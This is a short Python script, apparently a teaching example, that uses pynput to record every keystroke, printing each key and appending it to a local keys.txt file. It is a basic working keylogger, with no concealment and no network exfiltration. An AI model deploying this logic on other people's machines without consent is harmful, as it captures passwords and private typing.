from pynput import keyboard

# This function will run every time a key is pressed
def on_press(key):
    try:
        # Try to log the actual character
        print(f"Key {key.char} pressed")
        with open("keys.txt", "a") as f:
            f.write(f"{key.char}\n")
    except AttributeError:
        # Handles special keys like shift, enter, etc.
        print(f"Special key {key} pressed")
        with open("keys.txt", "a") as f:
            f.write(f"{key}\n")

# Start listening to the keyboard
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()